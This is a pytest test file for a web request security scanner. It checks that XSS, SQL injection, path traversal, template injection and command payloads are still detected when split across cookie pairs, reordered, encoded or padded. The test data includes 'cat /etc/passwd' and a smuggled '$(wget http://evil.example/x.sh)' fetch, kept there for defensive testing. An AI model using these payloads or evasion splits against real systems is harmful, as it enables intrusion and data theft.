import logging
import urllib.parse
from collections.abc import Sequence

import pytest

from guard_core._utils import body_content_scan
from guard_core.handlers.suspatterns_handler import sus_patterns_handler
from guard_core.models import SecurityConfig
from guard_core.utils import detect_penetration_attempt
from tests.conftest import MockGuardRequest

_Value = str | bytes
_XSS = "<script>alert(1)</script>"
_CMD = "cat /etc/passwd"
_JWT = (
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
    "eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ."
    "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
)
_VALUE_CAP_LINE = "detection_max_scan_values ({}) reached"
_REMAINDER_HIT_LINE = "Suspicious pattern in Remaining headers"
_COOKIE_HIT_LINE = "Suspicious pattern in header 'Cookie'"


class _RepeatingHeaders:
    """Headers that keep a repeated name as separate fields."""

    def __init__(self, fields: Sequence[tuple[str, _Value]]) -> None:
        self._fields = list(fields)

    def items(self) -> list[tuple[str, _Value]]:
        return list(self._fields)

    def keys(self) -> list[str]:
        return [name for name, _ in self._fields]

    def get(self, key: str, default: _Value | None = None) -> _Value | None:
        return next((v for k, v in self._fields if k.lower() == key.lower()), default)

    def __getitem__(self, key: str) -> _Value:
        value = self.get(key)
        if value is None:
            raise KeyError(key)
        return value

    def __contains__(self, key: str) -> bool:
        return self.get(key) is not None


class _StrSubclass(str):
    pass


@pytest.fixture(autouse=True)
def _force_enhanced_detection_singleton() -> None:
    sus_patterns_handler.configure(SecurityConfig())


async def _is_threat(
    fields: Sequence[tuple[str, _Value]],
    config: SecurityConfig | None = None,
    query: dict[str, str] | None = None,
) -> bool:
    config = config or SecurityConfig()
    sus_patterns_handler.configure(config)
    request = MockGuardRequest(query_params=query or {})
    request.__dict__["_headers"] = _RepeatingHeaders(fields)
    return (await detect_penetration_attempt(request, config)).is_threat


def _thirds(text: str) -> list[str]:
    size = -(-len(text) // 3)
    return [text[i : i + size] for i in range(0, len(text), size)]


def _cookie(chunks: list[str], names: list[str] | None = None) -> str:
    names = names or [f"p{i}" for i in range(1, len(chunks) + 1)]
    return "; ".join(f"{n}={c}" for n, c in zip(names, chunks, strict=True))


def _pads(count: int, prefix: str = "pad") -> list[str]:
    return [f"{prefix}{i}=1" for i in range(count)]


def _log_text(caplog: pytest.LogCaptureFixture) -> str:
    return "\n".join(record.getMessage() for record in caplog.records)


_PAYLOADS = {
    "xss": "<script>alert(document.domain)</script>",
    "xss2": "<img src=x onerror=alert(1)>",
    "sqli": "1' UNION SELECT username,password FROM users--",
    "sqli2": "' OR '1'='1' --",
    "trav": "../../../../etc/passwd",
    "ssti": "{{7*7}}{{config.items()}}",
    "cmd": "cat /etc/passwd",
    "cmd2": "$(wget http://evil.example/x.sh)",
}


def _split(text: str, count: int) -> list[str]:
    size = max(1, -(-len(text) // count))
    return [text[i : i + size] for i in range(0, len(text), size)]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "cookie",
    [
        "b1=cat /etc/pas; a1=swd",
        "p2=swd; p1=cat /etc/pas",
        "p1=cat /etc/pas; p2=swd",
        "b=<script>alert(1)</sc; a=ript>",
        "b=ript>; a=<script>alert(1)</sc",
    ],
)
async def test_each_order_of_the_chunks_is_detected_whichever_one_the_app_reads(
    cookie: str,
) -> None:
    assert await _is_threat([("Cookie", cookie)]) is True


@pytest.mark.asyncio
async def test_a_split_is_found_when_either_order_rebuilds_it() -> None:
    misses = []
    for label, payload in _PAYLOADS.items():
        for encoding in ("raw", "pct"):
            text = (
                payload if encoding == "raw" else urllib.parse.quote(payload, safe="")
            )
            for count in (2, 3, 5):
                chunks = _split(text, count)
                if any(c == "" or c != c.strip(" ") for c in chunks):
                    continue
                for names in (
                    [f"p{i}" for i in range(1, len(chunks) + 1)],
                    [f"part{i}" for i in range(1, len(chunks) + 1)],
                ):
                    for ordered in (list(zip(names, chunks, strict=True)), None):
                        pairs = ordered or list(
                            reversed(list(zip(names, chunks, strict=True)))
                        )
                        for fields in (1, 3):
                            per = -(-len(pairs) // fields)
                            cookies = [
                                ("Cookie", "; ".join(f"{n}={c}" for n, c in group))
                                for group in (
                                    pairs[i : i + per]
                                    for i in range(0, len(pairs), per)
                                )
                            ]
                            if not await _is_threat(
                                [("Accept", "text/html"), *cookies]
                            ):
                                misses.append(
                                    (label, encoding, count, names[0], fields)
                                )
    assert misses == []


def test_both_orders_are_separate_values_never_one_joined_text() -> None:
    items = [("Cookie", "part2=B"), ("Cookie", "part1=A")]
    assert body_content_scan._cookie_values_rejoined(items) == ["BA", "AB"]


@pytest.mark.asyncio
async def test_a_header_name_is_scanned_for_a_str_subclass_value() -> None:
    for name in (_XSS, "1' UNION SELECT a,b FROM c--"):
        assert await _is_threat([("Accept", "x"), (name, "1")]) is True
        assert await _is_threat([("Accept", "x"), (name, _StrSubclass("1"))]) is True


@pytest.mark.asyncio
async def test_a_header_name_is_scanned_for_a_bytes_value() -> None:
    # GuardRequestHeaders.items() is typed to yield str values
    # (guard_core/protocols/request_protocol.py:63), so bytes is outside the
    # protocol; a non-conforming adapter still gets the name scan.
    assert await _is_threat([("Accept", "x"), (_XSS, b"1")]) is True


@pytest.mark.asyncio
@pytest.mark.parametrize("fields", [1, 3])
@pytest.mark.parametrize("where", ["before", "after"])
async def test_padding_pairs_cannot_starve_the_join(fields: int, where: str) -> None:
    chunks = [f"p{i}={c}" for i, c in enumerate(_thirds(_XSS), 1)]
    pads = _pads(600)
    pairs = pads + chunks if where == "before" else chunks + pads
    per = -(-len(pairs) // fields)
    cookies = [
        ("Cookie", "; ".join(pairs[i : i + per])) for i in range(0, len(pairs), per)
    ]
    assert await _is_threat([("Accept", "text/html"), *cookies]) is True


@pytest.mark.asyncio
async def test_a_value_cap_of_two_still_scans_the_join() -> None:
    config = SecurityConfig(detection_max_scan_values=2)
    cookie = _cookie(["<scr", "ipt>ale", "rt(1)</scr", "ipt>"])
    assert (
        await _is_threat([("Accept", "text/html"), ("Cookie", cookie)], config) is True
    )


@pytest.mark.asyncio
async def test_a_split_that_no_join_rebuilds_meets_the_char_cap_path(
    caplog: pytest.LogCaptureFixture,
) -> None:
    caplog.set_level(logging.INFO)
    config = SecurityConfig(detection_max_scan_chars=1024)
    third_order = ["n2=<scr", "n3=ipt>", "n1=ipt>alert(1)</scr"]
    cookie = "; ".join(_pads(300) + third_order)
    assert (
        await _is_threat([("Accept", "text/html"), ("Cookie", cookie)], config) is False
    )
    assert "detection_max_scan_chars (1024) reached" in _log_text(caplog)


@pytest.mark.asyncio
async def test_a_join_longer_than_the_char_cap_is_still_scanned_first() -> None:
    config = SecurityConfig(detection_max_scan_chars=1024)
    cookie = (
        _cookie(["<scr", "ipt>ale", "rt(1)</scr", "ipt>"])
        + "; "
        + "; ".join(_pads(300))
    )
    assert (
        await _is_threat([("Accept", "text/html"), ("Cookie", cookie)], config) is True
    )


@pytest.mark.asyncio
async def test_a_cookie_the_operator_excluded_gets_no_join_scan(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def boom(_items: list[tuple[str, str]]) -> list[str]:
        raise AssertionError("the join of an excluded Cookie header was built")

    monkeypatch.setattr(body_content_scan, "_cookie_values_rejoined", boom)
    config = SecurityConfig(excluded_detection_headers={"cookie"})
    cookie = _cookie(_thirds(_XSS))
    assert await _is_threat([("Cookie", cookie)], config) is False
    assert await _is_threat([("Cookie", f"a={_XSS}; b=2")], config) is False


@pytest.mark.asyncio
@pytest.mark.parametrize("payload", [_XSS, _CMD], ids=["xss", "cmd"])
async def test_padding_before_the_cookie_header_leaves_the_split_detected(
    payload: str, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.INFO)
    cookie = _cookie(_thirds(payload))
    query = {f"q{i}": "1" for i in range(600)}
    assert await _is_threat([("Cookie", cookie)], query=query) is True
    text = _log_text(caplog)
    assert _VALUE_CAP_LINE.format(512) in text
    assert _REMAINDER_HIT_LINE in text
    caplog.clear()
    padded = [(f"X-Pad-{i}", "1") for i in range(600)] + [("Cookie", cookie)]
    assert await _is_threat(padded) is True
    text = _log_text(caplog)
    # the join is scanned before the padding, inside the budget: the hit is the
    # Cookie header's own and the cap line 4ac7275d logged here does not appear
    assert _COOKIE_HIT_LINE in text
    assert _VALUE_CAP_LINE.format(512) not in text
    caplog.clear()
    config = SecurityConfig(detection_max_scan_values=2)
    assert await _is_threat([("Cookie", cookie)], config) is True
    text = _log_text(caplog)
    assert _VALUE_CAP_LINE.format(2) in text
    assert _REMAINDER_HIT_LINE in text


@pytest.mark.asyncio
@pytest.mark.parametrize("payload", [_XSS, _CMD], ids=["xss", "cmd"])
async def test_the_same_chunks_in_one_pair_keep_the_verdict_among_padding(
    payload: str,
) -> None:
    query = {f"q{i}": "1" for i in range(600)}
    assert await _is_threat([("Cookie", f"a={payload}")], query=query) is True
    config = SecurityConfig(detection_max_scan_values=2)
    assert await _is_threat([("Cookie", f"a={payload}")], config) is True


@pytest.mark.asyncio
@pytest.mark.parametrize("fields", [1, 3])
@pytest.mark.parametrize("where", ["first", "middle", "last"])
async def test_one_attack_pair_among_padding_keeps_its_verdict(
    fields: int, where: str, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.INFO)
    pairs = _pads(600)
    pairs.insert({"first": 0, "middle": 300, "last": 600}[where], f"a={_XSS}")
    per = -(-len(pairs) // fields)
    cookies = [
        ("Cookie", "; ".join(pairs[i : i + per])) for i in range(0, len(pairs), per)
    ]
    assert await _is_threat([("Accept", "text/html"), *cookies]) is True
    text = _log_text(caplog)
    assert _COOKIE_HIT_LINE in text
    assert _VALUE_CAP_LINE.format(512) not in text


@pytest.mark.asyncio
@pytest.mark.parametrize("cap", [2, 3])
@pytest.mark.parametrize(
    "cookie",
    [
        f"session={_JWT}; b=2; a=1",
        f"b=2; session={_JWT}; a=1",
        f"b=2; a=1; session={_JWT}",
    ],
    ids=["first", "middle", "last"],
)
async def test_a_pair_only_the_scorer_flags_keeps_its_verdict_at_a_low_cap(
    cookie: str, cap: int
) -> None:
    config = SecurityConfig(
        detection_semantic_threshold=0.3, detection_max_scan_values=cap
    )
    assert await _is_threat([("Cookie", cookie)], config) is True
